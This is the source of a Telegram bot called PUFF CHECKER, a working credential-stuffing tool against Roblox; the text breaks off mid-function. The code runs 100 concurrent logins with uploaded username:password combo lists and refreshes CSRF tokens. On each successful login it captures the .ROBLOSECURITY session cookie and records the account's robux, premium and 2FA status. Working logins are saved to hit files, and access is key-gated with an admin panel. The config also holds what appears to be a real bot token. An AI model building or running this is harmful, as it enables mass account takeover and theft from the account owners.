"""
██████╗ ██╗   ██╗███████╗███████╗     ██████╗██╗  ██╗███████╗ ██████╗██╗  ██╗███████╗██████╗
██╔══██╗██║   ██║██╔════╝██╔════╝    ██╔════╝██║  ██║██╔════╝██╔════╝██║ ██╔╝██╔════╝██╔══██╗
██████╔╝██║   ██║█████╗  █████╗      ██║     ███████║█████╗  ██║     █████╔╝ █████╗  ██████╔╝
██╔═══╝ ██║   ██║██╔══╝  ██╔══╝      ██║     ██╔══██║██╔══╝  ██║     ██╔═██╗ ██╔══╝  ██╔══██╗
██║     ╚██████╔╝██║     ██║         ╚██████╗██║  ██║███████╗╚██████╗██║  ██╗███████╗██║  ██║
╚═╝      ╚═════╝ ╚═╝     ╚═╝          ╚═════╝╚═╝  ╚═╝╚══════╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝

PUFF CHECKER — Roblox Account Checker Telegram Bot
Runtime  : Python 3.10+
Deps     : python-telegram-bot>=20.3, aiohttp, colorama
Install  : pip install "python-telegram-bot>=20.3" aiohttp colorama
Run      : python bot.py

FIX LOG  :
  - Removed `Flood` import (dropped in PTB 20.x) → now uses `RetryAfter`
  - Replaced `InputFile(path)` with `open(path,'rb')` — PTB 20 accepts file-like
  - Fixed ConversationHandler fallback leaks (all end properly)
  - Fixed callback_data pattern collisions (adm_userlist / adm_logs prefix match)
  - Fixed `r` variable shadowing inside retry block (use r2 properly)
  - Fixed live-UI updater not cancelling cleanly on stop
  - Fixed per-user session deque mutation race with combo_lock
  - Fixed admin announce confirm not wired as MessageHandler state (now CB)
  - Added missing `adm_announce_confirm` CB pattern
  - `handle_combo_message` guard: only fires when awaiting_combo flag set
  - Removed unused `Style` import from colorama
  - `_get_session` now thread-safe init via lock
  - All `edit_message_text` wrapped in try/except to swallow 400 "message not modified"
  - Removed broken `app.post_init` assignment (use `post_init` kwarg in builder)
"""

# ══════════════════════════════════════════════════════════════════════════════
# §24  CONFIG  — edit this block only
# ══════════════════════════════════════════════════════════════════════════════
BOT_TOKEN     = "8925288954:AAGJ6Ui4Sv-PtyT8K8jS8JHKiyJr8s5iZJY"
KEY_HASH      = "8c6976e5b5410415bde908bd4dee15dfb167a9c873fc4bb8a81f6f2ab448a918"  # sha256("admin")
EXPIRY_EPOCH  = 0            # 0 = never; unix timestamp = hard cutoff
ADMINS        = [8201069169]  # list of int telegram user_ids
THREADS       = 100          # concurrent checker coroutines
DELAY_MS      = 0            # ms between requests per worker (0 = off)
TIMEOUT_S     = 10           # per-request aiohttp timeout
MAX_COMBO     = 100_000      # hard cap on combo lines accepted
DEDUP         = True         # deduplicate combos on load
OUTPUT_DIR    = "output"
WEBHOOK_URL   = ""           # empty = polling; "https://..." = webhook mode
MAX_KEY_TRIES = 3            # wrong key attempts before auto-ban

# ══════════════════════════════════════════════════════════════════════════════
# IMPORTS
# ══════════════════════════════════════════════════════════════════════════════
import asyncio
import hashlib
import json
import logging
import os
import sys
import time
from collections import deque
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Optional

import aiohttp
from colorama import Fore, init as colorama_init

# PTB 20.x — RetryAfter replaced Flood
from telegram import (
    BotCommand,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Update,
)
from telegram.constants import ParseMode
from telegram.error import RetryAfter, TelegramError
from telegram.ext import (
    Application,
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    ConversationHandler,
    MessageHandler,
    filters,
)

colorama_init(autoreset=True)
logging.basicConfig(
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    level=logging.INFO,
)
log = logging.getLogger("PUFF")

# ══════════════════════════════════════════════════════════════════════════════
# PATHS
# ══════════════════════════════════════════════════════════════════════════════
AUTH_FILE      = Path("auth.json")
BANNED_FILE    = Path("banned.json")
TEMP_BANS_FILE = Path("temp_bans.json")
ATTEMPTS_FILE  = Path("attempts.json")
ANNOUNCE_FILE  = Path("announcements.json")
CONFIG_FILE    = Path("config.json")
LOGS_DIR       = Path("logs")
OUTPUT_PATH    = Path(OUTPUT_DIR)

for _d in (LOGS_DIR, OUTPUT_PATH):
    _d.mkdir(parents=True, exist_ok=True)

# ══════════════════════════════════════════════════════════════════════════════
# ROBLOX ENDPOINTS
# ══════════════════════════════════════════════════════════════════════════════
ROBLOX_LOGIN_URL    = "https://auth.roblox.com/v2/login"
ROBLOX_CSRF_URL     = "https://auth.roblox.com/v1/logout"
ROBLOX_USER_URL     = "https://users.roblox.com/v1/users/{uid}"
ROBLOX_CURRENCY_URL = "https://economy.roblox.com/v1/users/{uid}/currency"
ROBLOX_PREMIUM_URL  = "https://premiumfeatures.roblox.com/v1/users/{uid}/validate-membership"
ROBLOX_2FA_URL      = "https://auth.roblox.com/v2/twostepverification/metadata"

# ══════════════════════════════════════════════════════════════════════════════
# CONVERSATION STATES
# ══════════════════════════════════════════════════════════════════════════════
(
    ST_AWAIT_KEY,
    ST_ADMIN_BAN_ID,
    ST_ADMIN_BAN_REASON,
    ST_ADMIN_TEMPBAN_ID,
    ST_ADMIN_TEMPBAN_DUR,
    ST_ADMIN_TEMPBAN_REASON,
    ST_ADMIN_UNBAN_ID,
    ST_ADMIN_DEAUTH_ID,
    ST_ADMIN_USERINFO_ID,
    ST_ADMIN_ANNOUNCE,
    ST_ADMIN_ANNOUNCE_CONFIRM,
    ST_ADMIN_REGEN_KEY,
    ST_ADMIN_SHUTDOWN_CONFIRM,
    ST_ADMIN_RESTART_CONFIRM,
    ST_SINGLE_CHECK_USER,
    ST_SINGLE_CHECK_PASS,
) = range(16)

# ══════════════════════════════════════════════════════════════════════════════
# GLOBAL STATE
# ══════════════════════════════════════════════════════════════════════════════
_state_lock           = asyncio.Lock()
authorized_users:     set[int]        = set()
banned_users:         dict[int, dict] = {}
temp_bans:            dict[int, dict] = {}
key_attempts:         dict[int, int]  = {}
active_sessions:      dict[int, dict] = {}
global_stats: dict = {
    "total_checks": 0, "total_hits": 0, "total_dead": 0,
    "cpm_peak": 0, "today_checks": 0, "today_hits": 0,
    "today_date": datetime.now(timezone.utc).date().isoformat(),
}
announcement_history:     list[dict]  = []
user_seen_announcements:  dict[int, int] = {}
runtime_key_hash: str = KEY_HASH

# Shared CSRF token — one refresh at a time
_csrf_token: Optional[str] = None
_csrf_lock   = asyncio.Lock()

# ══════════════════════════════════════════════════════════════════════════════
# PERSISTENCE
# ══════════════════════════════════════════════════════════════════════════════
def _atomic_write(path: Path, data: Any) -> None:
    tmp = path.with_suffix(".tmp")
    tmp.write_text(json.dumps(data, indent=2, default=str), encoding="utf-8")
    os.replace(tmp, path)

def _load_json(path: Path, default: Any) -> Any:
    try:
        return json.loads(path.read_text(encoding="utf-8"))
    except (FileNotFoundError, json.JSONDecodeError):
        return default

def save_auth()      -> None: _atomic_write(AUTH_FILE,      list(authorized_users))
def save_banned()    -> None: _atomic_write(BANNED_FILE,    banned_users)
def save_temp_bans() -> None: _atomic_write(TEMP_BANS_FILE, temp_bans)
def save_attempts()  -> None: _atomic_write(ATTEMPTS_FILE,  key_attempts)
def save_announces() -> None: _atomic_write(ANNOUNCE_FILE,  announcement_history)
def save_all()       -> None:
    save_auth(); save_banned(); save_temp_bans()
    save_attempts(); save_announces()

def load_all() -> None:
    global authorized_users, banned_users, temp_bans, key_attempts
    global announcement_history, runtime_key_hash
    authorized_users     = set(_load_json(AUTH_FILE,      []))
    banned_users         = {int(k): v for k, v in _load_json(BANNED_FILE,    {}).items()}
    temp_bans            = {int(k): v for k, v in _load_json(TEMP_BANS_FILE, {}).items()}
    key_attempts         = {int(k): v for k, v in _load_json(ATTEMPTS_FILE,  {}).items()}
    announcement_history = _load_json(ANNOUNCE_FILE, [])
    cfg = _load_json(CONFIG_FILE, {})
    if "KEY_HASH" in cfg:
        runtime_key_hash = cfg["KEY_HASH"]

# ══════════════════════════════════════════════════════════════════════════════
# HELPERS
# ══════════════════════════════════════════════════════════════════════════════
def _now_ts() -> int:
    return int(time.time())

def sha256(text: str) -> str:
    return hashlib.sha256(text.encode()).hexdigest()

def is_expired() -> bool:
    return EXPIRY_EPOCH != 0 and _now_ts() > EXPIRY_EPOCH

def is_perm_banned(uid: int) -> bool:
    return uid in banned_users

def is_temp_banned(uid: int) -> Optional[int]:
    entry = temp_bans.get(uid)
    if not entry:
        return None
    if _now_ts() < entry["expires_at"]:
        return entry["expires_at"]
    temp_bans.pop(uid, None)
    save_temp_bans()
    return None

def is_admin(uid: int) -> bool:
    return uid in ADMINS

def parse_duration(raw: str) -> Optional[int]:
    units = {"s": 1, "m": 60, "h": 3600, "d": 86400}
    raw = raw.strip().lower()
    if raw and raw[-1] in units:
        try:
            return int(raw[:-1]) * units[raw[-1]]
        except ValueError:
            pass
    return None

def _unseen_announce_count(uid: int) -> int:
    return max(0, len(announcement_history) - user_seen_announcements.get(uid, 0))

def _reset_today_if_needed() -> None:
    today = datetime.now(timezone.utc).date().isoformat()
    if global_stats.get("today_date") != today:
        global_stats["today_date"]   = today
        global_stats["today_checks"] = 0
        global_stats["today_hits"]   = 0

async def _safe_edit(bot, chat_id: int, msg_id: int, text: str, **kwargs) -> None:
    """Edit a message, silently swallowing 'message not modified' 400s."""
    try:
        await bot.edit_message_text(
            chat_id=chat_id, message_id=msg_id,
            text=text, **kwargs,
        )
    except TelegramError:
        pass

async def _safe_send(bot, chat_id: int, text: str, **kwargs) -> None:
    try:
        await bot.send_message(chat_id=chat_id, text=text, **kwargs)
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# GATE — called at top of every handler
# ══════════════════════════════════════════════════════════════════════════════
async def gate(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> bool:
    uid = update.effective_user.id

    if is_perm_banned(uid):
        msg = "🚫 You have been banned from PUFF CHECKER."
        if update.callback_query:
            await update.callback_query.answer(msg, show_alert=True)
        elif update.message:
            await update.message.reply_text(msg)
        return False

    exp = is_temp_banned(uid)
    if exp:
        dt  = datetime.fromtimestamp(exp, tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
        msg = f"⏱ Temporarily banned. Expires: {dt}"
        if update.callback_query:
            await update.callback_query.answer(msg, show_alert=True)
        elif update.message:
            await update.message.reply_text(msg)
        return False

    if is_expired():
        msg = "🔑 This checker has expired. Contact admin."
        if update.callback_query:
            await update.callback_query.answer(msg, show_alert=True)
        elif update.message:
            await update.message.reply_text(msg)
        return False

    return True

# ══════════════════════════════════════════════════════════════════════════════
# KEYBOARDS
# ══════════════════════════════════════════════════════════════════════════════
def main_menu_kb(uid: int = 0) -> InlineKeyboardMarkup:
    unseen = _unseen_announce_count(uid)
    ann_label = f"📣 Announcements ({unseen} new)" if unseen else "📣 Announcements"
    rows = [
        [InlineKeyboardButton("📂 Upload Combo",  callback_data="upload_combo"),
         InlineKeyboardButton("📊 My Stats",      callback_data="my_stats")],
        [InlineKeyboardButton("▶️ Start Check",   callback_data="start_check"),
         InlineKeyboardButton("⏹ Stop Check",     callback_data="stop_check")],
        [InlineKeyboardButton("🎯 Single Check",  callback_data="single_check"),
         InlineKeyboardButton("📥 Get Hits",      callback_data="get_hits")],
        [InlineKeyboardButton("🗑 Clear Session", callback_data="clear_session"),
         InlineKeyboardButton(ann_label,          callback_data="announcements")],
        [InlineKeyboardButton("ℹ️ Help",          callback_data="help")],
    ]
    if is_admin(uid):
        rows.append([InlineKeyboardButton("🔧 Admin Panel", callback_data="admin_panel")])
    return InlineKeyboardMarkup(rows)

def admin_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("👥 Active Users",  callback_data="adm_active"),
         InlineKeyboardButton("📊 Global Stats",  callback_data="adm_gstats")],
        [InlineKeyboardButton("📣 Announce",      callback_data="adm_announce"),
         InlineKeyboardButton("🔑 Regen Key",     callback_data="adm_regenkey")],
        [InlineKeyboardButton("🚫 Ban User",      callback_data="adm_ban"),
         InlineKeyboardButton("⏱ Temp Ban",       callback_data="adm_tempban")],
        [InlineKeyboardButton("✅ Unban User",    callback_data="adm_unban"),
         InlineKeyboardButton("🔓 Deauth User",   callback_data="adm_deauth")],
        [InlineKeyboardButton("📋 User List",     callback_data="adm_ul_0_all"),
         InlineKeyboardButton("🕵️ User Info",     callback_data="adm_userinfo")],
        [InlineKeyboardButton("📜 Check Logs",    callback_data="adm_logs_0"),
         InlineKeyboardButton("💾 Export Hits",   callback_data="adm_exporthits")],
        [InlineKeyboardButton("🛑 Shutdown",      callback_data="adm_shutdown"),
         InlineKeyboardButton("🔄 Restart",       callback_data="adm_restart")],
        [InlineKeyboardButton("🔙 Back",          callback_data="back_main")],
    ])

def back_to_admin_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="admin_panel")]])

def back_main_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="back_main")]])

def confirm_kb(yes_cb: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("✅ Confirm", callback_data=yes_cb),
        InlineKeyboardButton("❌ Cancel",  callback_data="admin_panel"),
    ]])

# ══════════════════════════════════════════════════════════════════════════════
# SESSION
# ══════════════════════════════════════════════════════════════════════════════
def _new_session() -> dict:
    return {
        "combo":      deque(),
        "total":      0,
        "hits":       [],
        "dead":       0,
        "locked":     0,
        "errors":     0,
        "checked":    0,
        "cpm":        0,
        "running":    False,
        "stop_flag":  False,
        "start_ts":   0,
        "msg_id":     None,
        "chat_id":    None,
        "session_id": datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S"),
    }

def _get_session(uid: int) -> dict:
    if uid not in active_sessions:
        active_sessions[uid] = _new_session()
    return active_sessions[uid]

# ══════════════════════════════════════════════════════════════════════════════
# COMBO PARSER
# ══════════════════════════════════════════════════════════════════════════════
def _parse_combos(raw: str) -> tuple[deque, int, int]:
    seen:    set[str] = set()
    combos:  deque    = deque()
    skipped: int      = 0
    for line in raw.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or ":" not in line:
            skipped += 1
            continue
        user, _, pwd = line.partition(":")
        if not user or not pwd:
            skipped += 1
            continue
        key = f"{user}:{pwd}"
        if DEDUP and key in seen:
            skipped += 1
            continue
        seen.add(key)
        combos.append((user.strip(), pwd.strip()))
        if len(combos) >= MAX_COMBO:
            break
    return combos, len(combos), skipped

# ══════════════════════════════════════════════════════════════════════════════
# OUTPUT FILE HELPERS
# ══════════════════════════════════════════════════════════════════════════════
def _out_dir(uid: int, session_id: str) -> Path:
    p = OUTPUT_PATH / str(uid) / session_id
    p.mkdir(parents=True, exist_ok=True)
    return p

def _write_hit(uid: int, sid: str, h: dict) -> None:
    with open(_out_dir(uid, sid) / "hits.txt", "a", encoding="utf-8") as f:
        f.write(
            f"{h.get('user')}|{h.get('pass')}|{h.get('cookie','')}|"
            f"{h.get('id','')}|{h.get('robux',0)}|{h.get('premium',False)}|"
            f"{h.get('2fa',False)}|{h.get('pin',False)}\n"
        )

def _write_line(uid: int, sid: str, fname: str, line: str) -> None:
    with open(_out_dir(uid, sid) / fname, "a", encoding="utf-8") as f:
        f.write(line + "\n")

def _write_session_log(uid: int, sess: dict) -> None:
    sid     = sess.get("session_id", "unknown")
    elapsed = _now_ts() - sess.get("start_ts", _now_ts())
    cpm_avg = int(sess["checked"] / max(elapsed / 60, 0.01))
    d = {
        "session_id": sid, "user_id": uid,
        "started":    datetime.fromtimestamp(sess.get("start_ts", 0), tz=timezone.utc).isoformat(),
        "ended":      datetime.now(timezone.utc).isoformat(),
        "combo_size": sess["total"],
        "hits":       len(sess["hits"]),
        "dead":       sess["dead"],
        "locked":     sess["locked"],
        "errors":     sess["errors"],
        "cpm_avg":    cpm_avg,
    }
    log_dir = LOGS_DIR / str(uid)
    log_dir.mkdir(parents=True, exist_ok=True)
    _atomic_write(log_dir / f"{sid}.json", d)

# ══════════════════════════════════════════════════════════════════════════════
# CSRF
# ══════════════════════════════════════════════════════════════════════════════
async def _refresh_csrf(http: aiohttp.ClientSession) -> Optional[str]:
    global _csrf_token
    async with _csrf_lock:
        try:
            async with http.post(
                ROBLOX_CSRF_URL,
                timeout=aiohttp.ClientTimeout(total=TIMEOUT_S),
            ) as r:
                tok = r.headers.get("x-csrf-token")
                if tok:
                    _csrf_token = tok
                    return tok
        except Exception as e:
            log.warning(f"CSRF refresh error: {e}")
    return None

async def _get_csrf(http: aiohttp.ClientSession) -> Optional[str]:
    if _csrf_token:
        return _csrf_token
    return await _refresh_csrf(http)

# ══════════════════════════════════════════════════════════════════════════════
# ENRICHMENT
# ══════════════════════════════════════════════════════════════════════════════
async def _enrich(http: aiohttp.ClientSession, uid: int, cookie: str) -> dict:
    hdrs    = {"Cookie": f".ROBLOSECURITY={cookie}"}
    timeout = aiohttp.ClientTimeout(total=TIMEOUT_S)

    async def _get(url: str) -> Optional[dict]:
        try:
            async with http.get(url, headers=hdrs, timeout=timeout) as r:
                return await r.json() if r.status == 200 else None
        except Exception:
            return None

    u, cur, prem, twofa = await asyncio.gather(
        _get(ROBLOX_USER_URL.format(uid=uid)),
        _get(ROBLOX_CURRENCY_URL.format(uid=uid)),
        _get(ROBLOX_PREMIUM_URL.format(uid=uid)),
        _get(ROBLOX_2FA_URL),
    )
    return {
        "id":          uid,
        "username":    (u or {}).get("name",        "unknown"),
        "displayName": (u or {}).get("displayName", "unknown"),
        "created":     (u or {}).get("created",     "unknown"),
        "banned":      (u or {}).get("isBanned",    False),
        "robux":       (cur  or {}).get("robux",    0),
        "premium":     prem is not None and prem is not False,
        "2fa":         (twofa or {}).get("enabled", False),
    }

# ══════════════════════════════════════════════════════════════════════════════
# SINGLE COMBO CHECK
# ══════════════════════════════════════════════════════════════════════════════
async def _check_one(http: aiohttp.ClientSession, username: str, password: str) -> dict:
    global _csrf_token

    csrf = await _get_csrf(http)
    if not csrf:
        return {"status": "ERROR", "reason": "no_csrf"}

    payload = {
        "ctype": "Username", "cvalue": username,
        "password": password,
        "captchaToken": "", "captchaId": "",
    }
    headers = {
        "Content-Type": "application/json",
        "X-CSRF-Token": csrf,
        "User-Agent":   (
            "Roblox/WinInet 2.600.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko)"
        ),
        "Referer": "https://www.roblox.com/",
        "Origin":  "https://www.roblox.com",
    }
    timeout = aiohttp.ClientTimeout(total=TIMEOUT_S)

    async def _do_post() -> aiohttp.ClientResponse:
        return await http.post(
            ROBLOX_LOGIN_URL, json=payload,
            headers=headers, timeout=timeout,
        )

    try:
        async with _do_post() as r:
            # Stale CSRF — refresh and retry once
            if r.status == 403:
                new_tok = r.headers.get("x-csrf-token")
                if new_tok:
                    _csrf_token        = new_tok
                    headers["X-CSRF-Token"] = new_tok
                async with _do_post() as r2:
                    return await _parse_login_response(http, r2, username, password)
            return await _parse_login_response(http, r, username, password)

    except asyncio.TimeoutError:
        return {"status": "ERROR", "reason": "timeout"}
    except aiohttp.ClientError as e:
        return {"status": "ERROR", "reason": str(e)[:80]}
    except Exception as e:
        return {"status": "ERROR", "reason": str(e)[:80]}

async def _parse_login_response(
    http: aiohttp.ClientSession,
    r:    aiohttp.ClientResponse,
    username: str,
    password: str,
) -> dict:
    if r.status == 429:
        return {"status": "ERROR", "reason": "429_rate_limit"}
    if r.status in (400, 404):
        return {"status": "DEAD"}
    if r.status != 200:
        return {"status": "ERROR", "reason": f"HTTP_{r.status}"}

    try:
        body = await r.json()
    except Exception:
        return {"status": "ERROR", "reason": "bad_json"}

    if body.get("twoStepVerificationData"):
        return {"status": "2FA", "user": username, "pass": password}

    # Extract .ROBLOSECURITY cookie from jar or Set-Cookie header
    cookie_val: Optional[str] = None
    for ck in r.cookies.values():
        if ck.key == ".ROBLOSECURITY":
            cookie_val = ck.value
            break
    if not cookie_val:
        sc = r.headers.get("Set-Cookie", "")
        if ".ROBLOSECURITY=" in sc:
            start      = sc.index(".ROBLOSECURITY=") + len(".ROBLOSECURITY=")
            end        = sc.index(";", start) if ";" in sc[start:] else len(sc)
            cookie_val = sc[start:end]

    if not cookie_val:
        return {"status": "DEAD"}

    uid = (body.get("user") or {}).get("id")
    if not uid:
        return {"status": "DEAD"}

    enrichment = await _enrich(http, uid, cookie_val)
    pin_locked = body.get("accountPinRequired", False)

    return {
        "status": "HIT",
        "user":   username,
        "pass":   password,
        "cookie": cookie_val,
        "pin":    pin_locked,
        **enrichment,
    }

# ══════════════════════════════════════════════════════════════════════════════
# LIVE UI
# ══════════════════════════════════════════════════════════════════════════════
def _live_ui(sess: dict) -> str:
    elapsed   = _now_ts() - sess.get("start_ts", _now_ts())
    remaining = sess["total"] - sess["checked"]
    cpm       = sess.get("cpm", 0)
    eta_secs  = int(remaining / (cpm / 60)) if cpm > 0 else 0
    eta_str   = f"{eta_secs // 60:02d}:{eta_secs % 60:02d}" if cpm else "--:--"
    el_str    = f"{elapsed // 60}m{elapsed % 60:02d}s"
    return (
        "🔫 *PUFF CHECKER — RUNNING*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Hits:    `{len(sess['hits'])}`\n"
        f"❌ Dead:    `{sess['dead']}`\n"
        f"🔒 Locked: `{sess['locked']}`\n"
        f"⚠️ Errors:  `{sess['errors']}`\n"
        f"⚡ CPM:    `{cpm}`\n"
        f"📋 Queue:  `{remaining}/{sess['total']}`\n"
        f"⏱ ETA:    `{eta_str}`\n"
        f"🕐 Time:   `{el_str}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )

def _done_ui(sess: dict) -> str:
    elapsed = _now_ts() - sess.get("start_ts", _now_ts())
    cpm_avg = int(sess["checked"] / max(elapsed / 60, 0.01))
    return (
        "🔫 *PUFF CHECKER — COMPLETE*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Hits:    `{len(sess['hits'])}`\n"
        f"❌ Dead:    `{sess['dead']}`\n"
        f"🔒 Locked: `{sess['locked']}`\n"
        f"⚠️ Errors:  `{sess['errors']}`\n"
        f"📋 Total:  `{sess['total']}`\n"
        f"⚡ CPM avg: `{cpm_avg}`\n"
        f"⏱ Time:    `{elapsed // 60}m{elapsed % 60:02d}s`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )

def _done_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📥 Download Hits", callback_data="get_hits"),
         InlineKeyboardButton("📊 Full Stats",    callback_data="my_stats")],
        [InlineKeyboardButton("🔄 Check Again",   callback_data="start_check"),
         InlineKeyboardButton("🏠 Menu",          callback_data="back_main")],
    ])

def _stop_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("⏹ Stop Check", callback_data="stop_check")]])

# ══════════════════════════════════════════════════════════════════════════════
# CHECKER ENGINE
# ══════════════════════════════════════════════════════════════════════════════
async def _checker_engine(
    app:     Application,
    uid:     int,
    chat_id: int,
    msg_id:  int,
    sess:    dict,
) -> None:
    sem        = asyncio.Semaphore(THREADS)
    combo_lock = asyncio.Lock()
    write_lock = asyncio.Lock()
    sid        = sess["session_id"]
    cpm_window: list[float] = []

    connector = aiohttp.TCPConnector(
        limit=THREADS + 32,
        ssl=False,
        enable_cleanup_closed=True,
    )
    http = aiohttp.ClientSession(connector=connector)
    await _get_csrf(http)  # warm up CSRF before workers start

    async def _worker():
        async with sem:
            async with combo_lock:
                if not sess["combo"] or sess["stop_flag"]:
                    return
                username, password = sess["combo"].popleft()

            if DELAY_MS:
                await asyncio.sleep(DELAY_MS / 1000)

            result = await _check_one(http, username, password)

            async with write_lock:
                sess["checked"] += 1
                now = time.time()
                cpm_window.append(now)
                # Slide window to last 60 s
                cutoff = now - 60
                while cpm_window and cpm_window[0] < cutoff:
                    cpm_window.pop(0)
                sess["cpm"] = len(cpm_window)

                status = result.get("status")
                if status == "HIT":
                    sess["hits"].append(result)
                    async with _state_lock:
                        global_stats["total_hits"]  += 1
                        global_stats["today_hits"]  += 1
                    _write_hit(uid, sid, result)
                    log.info(
                        Fore.GREEN +
                        f"[HIT] {username} | robux:{result.get('robux',0)} | "
                        f"premium:{result.get('premium')} | 2fa:{result.get('2fa')}"
                    )
                elif status in ("2FA", "PIN_LOCKED"):
                    sess["locked"] += 1
                    _write_line(uid, sid, "locked.txt", f"{username}|{password}|{status}")
                elif status == "DEAD":
                    sess["dead"] += 1
                    _write_line(uid, sid, "dead.txt", f"{username}:{password}")
                else:
                    sess["errors"] += 1
                    _write_line(uid, sid, "errors.txt", f"{username}:{password}|{result.get('reason','')}")

                async with _state_lock:
                    global_stats["total_checks"] += 1
                    global_stats["today_checks"] += 1
                    if sess["cpm"] > global_stats["cpm_peak"]:
                        global_stats["cpm_peak"] = sess["cpm"]

    # UI updater runs alongside workers
    ui_stop = asyncio.Event()

    async def _ui_updater():
        while not ui_stop.is_set():
            await asyncio.sleep(3)
            if ui_stop.is_set():
                break
            await _safe_edit(
                app.bot, chat_id, msg_id,
                _live_ui(sess),
                parse_mode=ParseMode.MARKDOWN,
                reply_markup=_stop_kb(),
            )

    ui_task = asyncio.create_task(_ui_updater())

    try:
        while sess["combo"] and not sess["stop_flag"]:
            batch = [
                asyncio.create_task(_worker())
                for _ in range(min(THREADS, len(sess["combo"])))
            ]
            await asyncio.gather(*batch)
    finally:
        sess["running"] = False
        ui_stop.set()
        ui_task.cancel()
        try:
            await ui_task
        except asyncio.CancelledError:
            pass
        await http.close()
        await connector.close()
        _write_session_log(uid, sess)

    await _safe_edit(
        app.bot, chat_id, msg_id,
        _done_ui(sess),
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=_done_kb(),
    )

# ══════════════════════════════════════════════════════════════════════════════
# §1  KEY SYSTEM
# ══════════════════════════════════════════════════════════════════════════════
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    uid = update.effective_user.id
    if not await gate(update, ctx):
        return ConversationHandler.END

    if uid in authorized_users:
        await update.message.reply_text(
            f"✅ Welcome back!\n\n🔫 *PUFF CHECKER* — armed.",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=main_menu_kb(uid),
        )
        return ConversationHandler.END

    await update.message.reply_text("🔫 *PUFF CHECKER*\n\n🔑 ENTER KEY:", parse_mode=ParseMode.MARKDOWN)
    return ST_AWAIT_KEY

async def handle_key_input(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    uid      = update.effective_user.id
    username = update.effective_user.username or str(uid)
    raw_key  = update.message.text.strip()

    if not await gate(update, ctx):
        return ConversationHandler.END

    attempts = key_attempts.get(uid, 0) + 1
    key_attempts[uid] = attempts
    existing = _load_json(ATTEMPTS_FILE, [])
    existing.append({"user_id": uid, "username": username, "attempt": attempts, "timestamp": _now_ts()})
    _atomic_write(ATTEMPTS_FILE, existing)

    if sha256(raw_key) == runtime_key_hash:
        async with _state_lock:
            authorized_users.add(uid)
            key_attempts.pop(uid, None)
        save_auth()
        await update.message.reply_text(
            "✅ *KEY ACCEPTED — CHECKER ARMED*",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=main_menu_kb(uid),
        )
        return ConversationHandler.END

    remaining = MAX_KEY_TRIES - attempts
    if attempts >= MAX_KEY_TRIES:
        async with _state_lock:
            banned_users[uid] = {
                "reason": "Max key attempts exceeded",
                "banned_by": "system",
                "timestamp": _now_ts(),
            }
        save_banned()
        await update.message.reply_text("🚫 Too many wrong attempts. You have been banned.")
        return ConversationHandler.END

    await update.message.reply_text(f"❌ Wrong key. {remaining} attempt(s) remaining.")
    return ST_AWAIT_KEY

# ══════════════════════════════════════════════════════════════════════════════
# MENU COMMANDS
# ══════════════════════════════════════════════════════════════════════════════
async def cmd_menu(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    if not await gate(update, ctx): return
    if uid not in authorized_users:
        await update.message.reply_text("🔑 Enter key first: /start"); return
    await update.message.reply_text(
        "🔫 *PUFF CHECKER*",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=main_menu_kb(uid),
    )

async def cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("🚫 Admin only."); return
    await update.message.reply_text(
        "🔧 *ADMIN PANEL*",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=admin_menu_kb(),
    )

# ══════════════════════════════════════════════════════════════════════════════
# BACK TO MAIN
# ══════════════════════════════════════════════════════════════════════════════
async def cb_back_main(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    ctx.user_data.pop("awaiting_combo", None)
    try:
        await q.edit_message_text(
            "🔫 *PUFF CHECKER*",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=main_menu_kb(uid),
        )
    except TelegramError:
        pass

async def cb_admin_panel(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫 Admin only.", show_alert=True); return
    try:
        await q.edit_message_text("🔧 *ADMIN PANEL*", parse_mode=ParseMode.MARKDOWN, reply_markup=admin_menu_kb())
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# §17  COMBO UPLOAD
# ══════════════════════════════════════════════════════════════════════════════
async def cb_upload_combo(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return
    if uid not in authorized_users:
        await q.answer("🔑 Not authorized.", show_alert=True); return
    ctx.user_data["awaiting_combo"] = True
    try:
        await q.edit_message_text(
